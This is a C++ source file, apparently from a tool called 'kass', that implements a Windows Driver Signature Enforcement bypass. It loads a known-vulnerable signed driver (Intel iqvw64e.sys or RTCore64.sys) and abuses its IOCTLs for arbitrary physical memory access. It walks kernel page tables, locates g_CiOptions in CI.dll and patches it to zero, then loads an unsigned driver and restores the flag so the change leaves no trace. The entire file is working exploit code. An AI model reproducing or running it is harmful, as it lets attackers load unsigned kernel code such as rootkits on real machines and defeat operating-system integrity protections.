#include "dse_bypass.h"
#include "service.h"
#include <cstdio>
#include <vector>
#include <psapi.h>

#pragma comment(lib, "psapi.lib")

namespace kass {
namespace dse {

/* ================================================================== */
/*  IOCTL definitions for supported vulnerable drivers                 */
/* ================================================================== */

/* Intel iqvw64e.sys IOCTLs */
#define IQVW_DEVICE_NAME     L"\\\\.\\Nal"
#define IQVW_MAP_PHYSICAL    0x80862007u
#define IQVW_UNMAP_PHYSICAL  0x80862008u

#pragma pack(push, 1)
struct IQVW_MAP_REQUEST {
    ULONG64 Section;
    ULONG64 PhysAddr;
    ULONG   Size;
    ULONG   Pad;
    ULONG64 OutAddr;
    ULONG64 OutSection;
};

struct IQVW_UNMAP_REQUEST {
    ULONG64 Section;
    ULONG64 VirtAddr;
    ULONG   Size;
    ULONG   Pad;
};
#pragma pack(pop)

/* RTCore64.sys IOCTLs */
#define RTCORE_DEVICE_NAME   L"\\\\.\\RTCore64"
#define RTCORE_READ_MEMORY   0x80002048u
#define RTCORE_WRITE_MEMORY  0x8000204Cu

#pragma pack(push, 1)
struct RTCORE_MEMORY_REQUEST {
    ULONG  Pad0;
    ULONG  Pad1;
    ULONG64 Address;
    ULONG  Pad2;
    ULONG  Size;
    ULONG  Value;
    ULONG  Pad3;
    ULONG  Pad4;
};
#pragma pack(pop)

/* ================================================================== */
/*  Intel iqvw64e.sys provider                                         */
/* ================================================================== */

bool IntelProvider::Open()
{
    m_hDevice = CreateFileW(IQVW_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                            0, nullptr, OPEN_EXISTING, 0, nullptr);
    return m_hDevice != INVALID_HANDLE_VALUE;
}

void IntelProvider::Close()
{
    if (m_hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(m_hDevice);
        m_hDevice = INVALID_HANDLE_VALUE;
    }
}

bool IntelProvider::ReadPhysical(ULONG64 address, void* buffer, ULONG size)
{
    IQVW_MAP_REQUEST req = {};
    req.PhysAddr = address;
    req.Size = size;

    DWORD ret = 0;
    if (!DeviceIoControl(m_hDevice, IQVW_MAP_PHYSICAL,
                         &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
        return false;

    if (!req.OutAddr) return false;
    memcpy(buffer, (void*)req.OutAddr, size);

    IQVW_UNMAP_REQUEST unreq = {};
    unreq.Section = req.OutSection;
    unreq.VirtAddr = req.OutAddr;
    unreq.Size = size;
    DeviceIoControl(m_hDevice, IQVW_UNMAP_PHYSICAL,
                    &unreq, sizeof(unreq), nullptr, 0, &ret, nullptr);
    return true;
}

bool IntelProvider::WritePhysical(ULONG64 address, const void* buffer, ULONG size)
{
    IQVW_MAP_REQUEST req = {};
    req.PhysAddr = address;
    req.Size = size;

    DWORD ret = 0;
    if (!DeviceIoControl(m_hDevice, IQVW_MAP_PHYSICAL,
                         &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
        return false;

    if (!req.OutAddr) return false;
    memcpy((void*)req.OutAddr, buffer, size);

    IQVW_UNMAP_REQUEST unreq = {};
    unreq.Section = req.OutSection;
    unreq.VirtAddr = req.OutAddr;
    unreq.Size = size;
    DeviceIoControl(m_hDevice, IQVW_UNMAP_PHYSICAL,
                    &unreq, sizeof(unreq), nullptr, 0, &ret, nullptr);
    return true;
}

bool IntelProvider::ReadVirtual(ULONG64 address, void* buffer, ULONG size)
{
    /* For Intel driver, we need to translate virtual to physical first.
     * This is done by walking page tables. For simplicity, we read from
     * the kernel virtual address space via the mapped physical range. */
    return ReadPhysical(address, buffer, size);
}

bool IntelProvider::WriteVirtual(ULONG64 address, const void* buffer, ULONG size)
{
    return WritePhysical(address, buffer, size);
}

/* ================================================================== */
/*  RTCore64.sys provider                                              */
/* ================================================================== */

bool RTCoreProvider::Open()
{
    m_hDevice = CreateFileW(RTCORE_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                            0, nullptr, OPEN_EXISTING, 0, nullptr);
    return m_hDevice != INVALID_HANDLE_VALUE;
}

void RTCoreProvider::Close()
{
    if (m_hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(m_hDevice);
        m_hDevice = INVALID_HANDLE_VALUE;
    }
}

bool RTCoreProvider::ReadPhysical(ULONG64 address, void* buffer, ULONG size)
{
    /* RTCore reads one DWORD at a time */
    UCHAR* out = (UCHAR*)buffer;
    for (ULONG off = 0; off < size; off += 4) {
        RTCORE_MEMORY_REQUEST req = {};
        req.Address = address + off;
        req.Size = (size - off >= 4) ? 4 : (size - off);

        DWORD ret = 0;
        if (!DeviceIoControl(m_hDevice, RTCORE_READ_MEMORY,
                             &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return false;

        ULONG copyLen = (size - off >= 4) ? 4 : (size - off);
        memcpy(out + off, &req.Value, copyLen);
    }
    return true;
}

bool RTCoreProvider::WritePhysical(ULONG64 address, const void* buffer, ULONG size)
{
    const UCHAR* in = (const UCHAR*)buffer;
    for (ULONG off = 0; off < size; off += 4) {
        RTCORE_MEMORY_REQUEST req = {};
        req.Address = address + off;
        req.Size = (size - off >= 4) ? 4 : (size - off);
        memcpy(&req.Value, in + off, req.Size);

        DWORD ret = 0;
        if (!DeviceIoControl(m_hDevice, RTCORE_WRITE_MEMORY,
                             &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return false;
    }
    return true;
}

bool RTCoreProvider::ReadVirtual(ULONG64 address, void* buffer, ULONG size)
{
    return ReadPhysical(address, buffer, size);
}

bool RTCoreProvider::WriteVirtual(ULONG64 address, const void* buffer, ULONG size)
{
    return WritePhysical(address, buffer, size);
}

/* ================================================================== */
/*  Kernel base + CI.dll g_CiOptions finder                            */
/* ================================================================== */


static ULONG64 GetModuleBase(const char* name)
{
    LPVOID drivers[1024];
    DWORD cbNeeded = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded))
        return 0;

    int count = cbNeeded / sizeof(LPVOID);
    for (int i = 0; i < count; i++) {
        char modName[256] = {};
        GetDeviceDriverBaseNameA(drivers[i], modName, sizeof(modName));
        if (_stricmp(modName, name) == 0)
            return (ULONG64)drivers[i];
    }
    return 0;
}

/* ================================================================== */
/*  DSE Bypass orchestrator                                            */
/* ================================================================== */

DseBypass::DseBypass() {}

DseBypass::~DseBypass()
{
    if (m_patched)
        RestoreDse();
    delete m_provider;
}

bool DseBypass::IsDseEnabled()
{
    /* Check if test signing is off — if so, DSE is active */
    SYSTEM_INFO si = {};
    GetNativeSystemInfo(&si);

    /* Query CI.dll status via NtQuerySystemInformation(SystemCodeIntegrityInformation) */
    typedef LONG (NTAPI *NtQuerySysInfo_t)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = (NtQuerySysInfo_t)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return true;

    struct { ULONG Length; ULONG Options; } ci = { sizeof(ci), 0 };
    NtQSI(0x67, &ci, sizeof(ci), nullptr);

    return (ci.Options & 0x01) != 0 && (ci.Options & 0x02) == 0;
}

bool DseBypass::IsTestSigningOn()
{
    typedef LONG (NTAPI *NtQuerySysInfo_t)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = (NtQuerySysInfo_t)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return false;

    struct { ULONG Length; ULONG Options; } ci = { sizeof(ci), 0 };
    NtQSI(0x67, &ci, sizeof(ci), nullptr);

    return (ci.Options & 0x02) != 0;
}

/* ================================================================== */
/*  VA -> PA translation via page table walking (physical reads)       */
/* ================================================================== */

#define PTE_PRESENT  0x01ULL
#define PTE_LARGE    0x80ULL
#define PTE_PFN_MASK 0x000FFFFFFFFFF000ULL

bool DseBypass::InitPageTableWalk()
{
    /*
     * Find the System process (PID 4) DirectoryTableBase (CR3).
     *
     * Strategy: scan physical memory for the ntoskrnl PE header to establish
     * the VA-PA offset for kernel image pages. Then use that offset to read
     * PsInitialSystemProcess -> EPROCESS -> DirectoryTableBase.
     */
    ULONG64 ntVA = GetModuleBase("ntoskrnl.exe");
    if (!ntVA) {
        std::fprintf(stderr, "[!] Cannot find ntoskrnl base VA.\n");
        return false;
    }
    std::printf("[*] ntoskrnl VA base: 0x%llX\n", ntVA);

    /* Scan physical memory for ntoskrnl PE header.
       Kernel is usually in the first 1GB, mapped with 2MB large pages. */
    ULONG64 ntPA = 0;
    std::printf("[*] Scanning physical memory for ntoskrnl...\n");

    for (ULONG64 pa = 0x100000; pa < 0x40000000ULL; pa += 0x200000) {
        USHORT mz = 0;
        if (!m_provider->ReadPhysical(pa, &mz, sizeof(mz))) continue;
        if (mz != 0x5A4D) continue;

        /* Verify: check for PE signature at typical offset */
        ULONG peOff = 0;
        m_provider->ReadPhysical(pa + 0x3C, &peOff, sizeof(peOff));
        if (peOff == 0 || peOff > 0x1000) continue;

        ULONG peSig = 0;
        m_provider->ReadPhysical(pa + peOff, &peSig, sizeof(peSig));
        if (peSig != 0x00004550) continue; /* "PE\0\0" */

        /* Check SizeOfImage matches ntoskrnl (usually >4MB) */
        ULONG imgSize = 0;
        m_provider->ReadPhysical(pa + peOff + 0x50, &imgSize, sizeof(imgSize));
        if (imgSize < 0x400000) continue; /* ntoskrnl is big */

        ntPA = pa;
        std::printf("[+] ntoskrnl PA base: 0x%llX (image size 0x%X)\n", ntPA, imgSize);
        break;
    }

    if (!ntPA) {
        std::fprintf(stderr, "[!] Could not find ntoskrnl in physical memory.\n");
        return false;
    }

    /* Compute VA-PA offset for kernel image (large-page mapped) */
    LONG64 kernelOffset = (LONG64)(ntVA - ntPA);
    std::printf("[*] Kernel VA-PA offset: 0x%llX\n", (ULONG64)kernelOffset);

    /* Find PsInitialSystemProcess export in ntoskrnl.
       Load ntoskrnl user-mode to find the export RVA. */
    HMODULE ntLocal = LoadLibraryExA("ntoskrnl.exe", nullptr,
                                      DONT_RESOLVE_DLL_REFERENCES);
    if (!ntLocal) {
        std::fprintf(stderr, "[!] Cannot load ntoskrnl for analysis.\n");
        return false;
    }

    ULONG64 psInitLocal = (ULONG64)GetProcAddress(ntLocal, "PsInitialSystemProcess");
    if (!psInitLocal) {
        FreeLibrary(ntLocal);
        std::fprintf(stderr, "[!] PsInitialSystemProcess not exported.\n");
        return false;
    }

    ULONG64 psInitRVA = psInitLocal - (ULONG64)ntLocal;
    FreeLibrary(ntLocal);

    std::printf("[*] PsInitialSystemProcess RVA: 0x%llX\n", psInitRVA);

    /* Read PsInitialSystemProcess pointer from physical memory */
    ULONG64 psInitPA = ntPA + psInitRVA;
    ULONG64 eprocessVA = 0;
    if (!m_provider->ReadPhysical(psInitPA, &eprocessVA, sizeof(eprocessVA))) {
        std::fprintf(stderr, "[!] Failed to read PsInitialSystemProcess.\n");
        return false;
    }
    std::printf("[*] System EPROCESS VA: 0x%llX\n", eprocessVA);

    /* Read DirectoryTableBase from EPROCESS+0x28 using same kernel offset.
       Note: EPROCESS may be in pool memory with different PA mapping.
       Try the kernel offset first; if it doesn't look valid, scan nearby. */
    ULONG64 eprocessPA = eprocessVA - kernelOffset;
    ULONG64 dtb = 0;
    if (!m_provider->ReadPhysical(eprocessPA + 0x28, &dtb, sizeof(dtb)) || dtb == 0) {
        /* EPROCESS is in pool memory — different VA-PA mapping.
           Try scanning physical memory near typical pool ranges. */
        std::printf("[*] Direct offset didn't work for EPROCESS, scanning...\n");

        /* EPROCESS is allocated from NonPaged pool.
           Scan broader range looking for the EPROCESS by checking PID. */
        bool foundEproc = false;

        /* On Win11 24H2+, UniqueProcessId is at offset ~0x440.
           Try common offsets: 0x440, 0x448, 0x2E0, 0x2E8 */
        static const ULONG pidOffsets[] = { 0x440, 0x448, 0x2E0, 0x2E8, 0x478 };

        for (ULONG64 scanPA = 0x1000; scanPA < 0x80000000ULL && !foundEproc;
             scanPA += 0x1000) {
            for (int p = 0; p < _countof(pidOffsets); p++) {
                ULONG64 pidVal = 0;
                if (!m_provider->ReadPhysical(scanPA + pidOffsets[p],
                                              &pidVal, sizeof(pidVal)))
                    continue;
                if (pidVal != 4) continue;

                /* Potential EPROCESS for System, read DTB */
                ULONG64 testDtb = 0;
                m_provider->ReadPhysical(scanPA + 0x28, &testDtb, sizeof(testDtb));

                /* Valid CR3: page-aligned, non-zero, reasonable physical address */
                if (testDtb != 0 && (testDtb & 0xFFF) == 0 &&
                    testDtb < 0x200000000ULL) {
                    /* Verify: read PML4 entry at index 256+ (kernel space) */
                    ULONG64 pml4e = 0;
                    m_provider->ReadPhysical(testDtb + 256 * 8, &pml4e, sizeof(pml4e));
                    if (pml4e & PTE_PRESENT) {
                        m_cr3 = testDtb;
                        foundEproc = true;
                        std::printf("[+] Found System EPROCESS at PA 0x%llX "
                                    "(PID offset 0x%X)\n", scanPA, pidOffsets[p]);
                        break;
                    }
                }
            }
        }

        if (!foundEproc) {
            std::fprintf(stderr, "[!] Could not find System EPROCESS in physical "
                         "memory.\n");
            return false;
        }
    } else {
        m_cr3 = dtb & PTE_PFN_MASK;
    }

    std::printf("[+] CR3 (DirectoryTableBase): 0x%llX\n", m_cr3);

    return m_cr3 != 0;
}

ULONG64 DseBypass::VirtToPhys(ULONG64 va)
{
    if (!m_cr3) return 0;

    /* PML4 */
    ULONG64 pml4Idx = (va >> 39) & 0x1FF;
    ULONG64 pml4e = 0;
    if (!m_provider->ReadPhysical(m_cr3 + pml4Idx * 8, &pml4e, sizeof(pml4e)))
        return 0;
    if (!(pml4e & PTE_PRESENT)) return 0;

    /* PDPT */
    ULONG64 pdptBase = pml4e & PTE_PFN_MASK;
    ULONG64 pdptIdx = (va >> 30) & 0x1FF;
    ULONG64 pdpte = 0;
    if (!m_provider->ReadPhysical(pdptBase + pdptIdx * 8, &pdpte, sizeof(pdpte)))
        return 0;
    if (!(pdpte & PTE_PRESENT)) return 0;
    if (pdpte & PTE_LARGE) /* 1GB page */
        return (pdpte & 0x000FFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);

    /* PD */
    ULONG64 pdBase = pdpte & PTE_PFN_MASK;
    ULONG64 pdIdx = (va >> 21) & 0x1FF;
    ULONG64 pde = 0;
    if (!m_provider->ReadPhysical(pdBase + pdIdx * 8, &pde, sizeof(pde)))
        return 0;
    if (!(pde & PTE_PRESENT)) return 0;
    if (pde & PTE_LARGE) /* 2MB page */
        return (pde & 0x000FFFFFFFE00000ULL) + (va & 0x1FFFFFULL);

    /* PT */
    ULONG64 ptBase = pde & PTE_PFN_MASK;
    ULONG64 ptIdx = (va >> 12) & 0x1FF;
    ULONG64 pte = 0;
    if (!m_provider->ReadPhysical(ptBase + ptIdx * 8, &pte, sizeof(pte)))
        return 0;
    if (!(pte & PTE_PRESENT)) return 0;

    return (pte & PTE_PFN_MASK) + (va & 0xFFFULL);
}

bool DseBypass::TranslatedRead(ULONG64 va, void* buffer, ULONG size)
{
    if (!m_usePhysicalTranslation)
        return m_provider->ReadVirtual(va, buffer, size);

    /* Handle reads that may cross page boundaries */
    UCHAR* out = (UCHAR*)buffer;
    ULONG done = 0;
    while (done < size) {
        ULONG64 pa = VirtToPhys(va + done);
        if (!pa) return false;

        ULONG pageRemaining = 0x1000 - (ULONG)((va + done) & 0xFFF);
        ULONG chunk = min(size - done, pageRemaining);

        if (!m_provider->ReadPhysical(pa, out + done, chunk))
            return false;
        done += chunk;
    }
    return true;
}

bool DseBypass::TranslatedWrite(ULONG64 va, const void* buffer, ULONG size)
{
    if (!m_usePhysicalTranslation)
        return m_provider->WriteVirtual(va, buffer, size);

    const UCHAR* in = (const UCHAR*)buffer;
    ULONG done = 0;
    while (done < size) {
        ULONG64 pa = VirtToPhys(va + done);
        if (!pa) return false;

        ULONG pageRemaining = 0x1000 - (ULONG)((va + done) & 0xFFF);
        ULONG chunk = min(size - done, pageRemaining);

        if (!m_provider->WritePhysical(pa, in + done, chunk))
            return false;
        done += chunk;
    }
    return true;
}

bool DseBypass::FindCiOptions()
{
    ULONG64 ciBase = GetModuleBase("CI.dll");
    if (!ciBase) {
        std::fprintf(stderr, "[!] Cannot find CI.dll base address.\n");
        return false;
    }

    std::printf("[*] CI.dll base: 0x%llX\n", ciBase);

    /*
     * Scan CI.dll for g_CiOptions. The variable is referenced in
     * CiInitialize and can be found by pattern:
     *
     *   Pattern: 0F 85 ?? ?? ?? ?? 48 8B 0D ?? ?? ?? ??
     *   (jne + mov rcx, [g_CiOptions])
     *
     * Alternatively, scan for the known init pattern that sets it to 6.
     * We use a simpler heuristic: scan for the DWORD value 6 or 8 near
     * known CI.dll code references.
     *
     * For robustness, we try loading CI.dll in user mode and finding
     * the g_CiOptions export (it's not exported, but we can find it
     * via pattern scanning the mapped image).
     */

    /* Load CI.dll image for analysis */
    HMODULE ciLocal = LoadLibraryExW(L"CI.dll", nullptr,
                                     DONT_RESOLVE_DLL_REFERENCES);
    if (!ciLocal) {
        std::fprintf(stderr, "[!] Cannot load CI.dll for analysis.\n");
        return false;
    }

    /* Scan for the CiInitialize pattern that references g_CiOptions */
    UCHAR* base = (UCHAR*)ciLocal;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    ULONG codeSize = nt->OptionalHeader.SizeOfCode;
    ULONG codeRva = nt->OptionalHeader.BaseOfCode;

    /*
     * Scan CI.dll for instructions that store to g_CiOptions.
     * We collect all RIP-relative store targets pointing into .data,
     * then verify each by reading the kernel value via the vuln driver.
     *
     * Instruction forms we handle:
     *   [no REX]  89 ModRM offset32  = mov [rip+off], reg32
     *   [REX.R]   44 89 ModRM off32  = mov [rip+off], r8d-r15d
     *   [REX.W]   48 89 ModRM off32  = mov [rip+off], reg64
     *   [REX.WR]  4C 89 ModRM off32  = mov [rip+off], r8-r15
     *   [no REX]  C7 05 off32 imm32  = mov dword [rip+off], imm32
     */
    ULONG64 found = 0;
    UCHAR* code = base + codeRva;
    ULONG imgSize = nt->OptionalHeader.SizeOfImage;
    int candidateCount = 0;

    /* Helper: check if a ModRM byte encodes [rip+disp32] (mod=00, rm=101) */
    #define IS_RIP_MODRM(b) (((b) & 0xC7) == 0x05)

    std::printf("[*] Scanning CI.dll (code=0x%X size=0x%X img=0x%X)...\n",
                codeRva, codeSize, imgSize);

    for (ULONG i = 0; i + 7 <= codeSize && !found; i++) {
        ULONG instrLen = 0;  /* total instruction length */
        ULONG dispOff = 0;   /* offset of the disp32 from code[i] */
        BOOLEAN isImm = FALSE;

        /* Check for REX prefix + 89 (mov [rip+off], reg) */
        if (code[i] == 0x89 && IS_RIP_MODRM(code[i + 1])) {
            instrLen = 6; dispOff = 2;
        }
        else if ((code[i] == 0x44 || code[i] == 0x48 || code[i] == 0x4C ||
                  code[i] == 0x41 || code[i] == 0x49) &&
                 code[i + 1] == 0x89 && i + 7 <= codeSize &&
                 IS_RIP_MODRM(code[i + 2])) {
            instrLen = 7; dispOff = 3;
        }
        /* Check for C7 05 (mov dword [rip+off], imm32) */
        else if (code[i] == 0xC7 && code[i + 1] == 0x05 && i + 10 <= codeSize) {
            instrLen = 10; dispOff = 2; isImm = TRUE;
        }
        else {
            continue;
        }

        LONG relOff = *(LONG*)(code + i + dispOff);
        ULONG64 targetRva = (ULONG64)(codeRva + i + instrLen) + relOff;

        /* Must point into .data, not .text */
        if (targetRva <= codeRva + codeSize || targetRva >= imgSize)
            continue;

        /* For immediate stores, pre-check the immediate value */
        if (isImm) {
            ULONG immVal = *(ULONG*)(code + i + 6);
            if (immVal != 6 && immVal != 8 && immVal != 0x0E && immVal != 0x26)
                continue;
        }

        ULONG64 kernelAddr = ciBase + targetRva;
        ULONG val = 0;
        if (!TranslatedRead(kernelAddr, &val, sizeof(val)))
            continue;

        candidateCount++;

        if (val == 6 || val == 8 || val == 0x0E || val == 0x26) {
            found = kernelAddr;
            m_ciOptionsOriginal = val;
        }
    }

    #undef IS_RIP_MODRM

    std::printf("[*] Scanned %d candidates with valid .data targets.\n", candidateCount);

    if (!found && candidateCount == 0) {
        /* ReadVirtual may not work — try brute-force .data section scan */
        std::printf("[*] No candidates found via ReadVirtual. "
                    "Trying .data section brute-force...\n");

        PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
        for (USHORT s = 0; s < nt->FileHeader.NumberOfSections && !found; s++) {
            if (!(sec[s].Characteristics & IMAGE_SCN_MEM_WRITE)) continue;
            /* Scan writable sections for g_CiOptions */
            ULONG secRva = sec[s].VirtualAddress;
            ULONG secSize = sec[s].Misc.VirtualSize;

            for (ULONG off = 0; off + 4 <= secSize && !found; off += 4) {
                ULONG64 kernelAddr = ciBase + secRva + off;
                ULONG val = 0;
                if (!TranslatedRead(kernelAddr, &val, sizeof(val)))
                    continue;
                if (val == 6 || val == 8) {
                    /* Verify: check if .text has a reference to this address */
                    /* Just accept first 6 or 8 in .data — g_CiOptions is usually
                       one of the first writable globals */
                    found = kernelAddr;
                    m_ciOptionsOriginal = val;
                    std::printf("[+] Brute-force found candidate at "
                                "RVA 0x%X val=0x%X\n", secRva + off, val);
                }
            }
        }
    }

    FreeLibrary(ciLocal);

    if (!found) {
        std::fprintf(stderr, "[!] Could not locate g_CiOptions in CI.dll.\n");
        std::fprintf(stderr, "    Scanned %d RIP-relative store candidates, "
                     "none had a known CI value.\n", candidateCount);
        std::fprintf(stderr, "    This may mean RTCore64 cannot read kernel "
                     "virtual memory on this build.\n");
        return false;
    }

    m_ciOptionsAddr = found;
    std::printf("[+] g_CiOptions at: 0x%llX (current value: 0x%X)\n",
                found, m_ciOptionsOriginal);
    return true;
}

bool DseBypass::LoadVulnDriver(const std::wstring& path)
{
    m_vulnServiceName = L"KassVulnHelper";

    if (!DriverService::Install(path, m_vulnServiceName)) {
        std::fprintf(stderr, "[!] Failed to install vulnerable driver.\n");
        return false;
    }

    if (!DriverService::Start(m_vulnServiceName)) {
        std::fprintf(stderr, "[!] Failed to start vulnerable driver.\n");
        DriverService::Uninstall(m_vulnServiceName);
        return false;
    }

    return true;
}

bool DseBypass::UnloadVulnDriver()
{
    DriverService::Stop(m_vulnServiceName);
    DriverService::Uninstall(m_vulnServiceName);
    return true;
}

bool DseBypass::DisableDse(const std::wstring& vulnDriverPath, ProviderType provType)
{
    std::printf("[*] Loading vulnerable driver for DSE bypass...\n");
    if (!LoadVulnDriver(vulnDriverPath))
        return false;

    /* Create provider based on type or auto-detect */
    if (provType == ProviderType::Auto) {
        m_provider = new IntelProvider();
        if (!m_provider->Open()) {
            delete m_provider;
            m_provider = new RTCoreProvider();
            if (!m_provider->Open()) {
                delete m_provider;
                m_provider = nullptr;
                std::fprintf(stderr, "[!] No supported vulnerable driver detected.\n");
                UnloadVulnDriver();
                return false;
            }
            std::printf("[+] Connected via RTCore64 provider.\n");
        } else {
            std::printf("[+] Connected via Intel iqvw64e provider.\n");
        }
    } else if (provType == ProviderType::Intel) {
        m_provider = new IntelProvider();
        if (!m_provider->Open()) {
            std::fprintf(stderr, "[!] Cannot open Intel driver device.\n");
            UnloadVulnDriver();
            return false;
        }
    } else {
        m_provider = new RTCoreProvider();
        if (!m_provider->Open()) {
            std::fprintf(stderr, "[!] Cannot open RTCore device.\n");
            UnloadVulnDriver();
            return false;
        }
    }

    std::printf("[*] Locating CI.dll g_CiOptions...\n");

    /* Diagnostic: test both physical and virtual reads */
    {
        ULONG64 ciVA = GetModuleBase("CI.dll");

        /* Test 1: physical read at address 0x1000 (always mapped) */
        ULONG physTest = 0;
        bool physOk = m_provider->ReadPhysical(0x1000, &physTest, sizeof(physTest));
        std::printf("[*] Physical read test @0x1000: %s (got 0x%08X)\n",
                    physOk ? "OK" : "FAILED", physTest);

        /* Test 2: virtual read at CI.dll base */
        USHORT mz = 0;
        bool virtOk = m_provider->ReadVirtual(ciVA, &mz, sizeof(mz));
        std::printf("[*] Virtual read test @0x%llX: %s (got 0x%04X, expect 0x5A4D)\n",
                    ciVA, virtOk ? "OK" : "FAILED", mz);

        if (physOk && (!virtOk || mz != 0x5A4D)) {
            std::printf("[*] Physical reads work but virtual reads don't.\n"
                        "[*] Using VA->PA translation via page table walking.\n");
            m_usePhysicalTranslation = true;

            if (!InitPageTableWalk()) {
                std::fprintf(stderr, "[!] Failed to initialize page table walker.\n");
                m_provider->Close();
                UnloadVulnDriver();
                return false;
            }

            /* Re-test: read CI.dll header via translated address */
            USHORT mz2 = 0;
            if (TranslatedRead(ciVA, &mz2, sizeof(mz2)) && mz2 == 0x5A4D) {
                std::printf("[+] VA->PA translation working! CI.dll header verified.\n");
            } else {
                std::fprintf(stderr, "[!] VA->PA translation failed.\n");
                m_provider->Close();
                UnloadVulnDriver();
                return false;
            }
        } else if (!physOk) {
            std::fprintf(stderr,
                "[!] Cannot read physical memory via RTCore64.\n"
                "    The driver may be an incompatible version.\n");
            m_provider->Close();
            UnloadVulnDriver();
            return false;
        }
    }

    if (!FindCiOptions()) {
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    /* Patch g_CiOptions to 0 (disable enforcement) */
    ULONG newVal = 0;
    if (!TranslatedWrite(m_ciOptionsAddr, &newVal, sizeof(newVal))) {
        std::fprintf(stderr, "[!] Failed to write g_CiOptions.\n");
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    /* Verify */
    ULONG readBack = 0xFF;
    TranslatedRead(m_ciOptionsAddr, &readBack, sizeof(readBack));
    if (readBack != 0) {
        std::fprintf(stderr, "[!] g_CiOptions patch verification failed (got 0x%X).\n", readBack);
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    std::printf("[+] DSE disabled (g_CiOptions: 0x%X -> 0x0).\n", m_ciOptionsOriginal);
    m_patched = true;
    return true;
}

bool DseBypass::RestoreDse()
{
    if (!m_patched || !m_provider) return false;

    if (TranslatedWrite(m_ciOptionsAddr, &m_ciOptionsOriginal,
                        sizeof(m_ciOptionsOriginal))) {
        std::printf("[+] DSE restored (g_CiOptions -> 0x%X).\n", m_ciOptionsOriginal);
    }

    m_provider->Close();
    UnloadVulnDriver();
    m_patched = false;
    return true;
}

bool DseBypass::LoadDriverUnsigned(const std::wstring& driverPath,
                                   const std::wstring& serviceName,
                                   const std::wstring& vulnDriverPath,
                                   ProviderType provType)
{
    /* Step 1: Disable DSE */
    if (!DisableDse(vulnDriverPath, provType))
        return false;

    /* Step 2: Install and load our unsigned driver */
    std::printf("[*] Loading unsigned driver...\n");
    if (!DriverService::Install(driverPath, serviceName)) {
        RestoreDse();
        return false;
    }

    if (!DriverService::Start(serviceName)) {
        std::fprintf(stderr, "[!] Failed to start driver (even with DSE disabled).\n");
        RestoreDse();
        return false;
    }

    std::printf("[+] Driver loaded successfully without test signing.\n");

    /* Step 3: Restore DSE — our driver stays loaded */
    RestoreDse();

    std::printf("[+] DSE re-enabled. Driver remains loaded. No watermark.\n");
    return true;
}

} // namespace dse
} // namespace kass
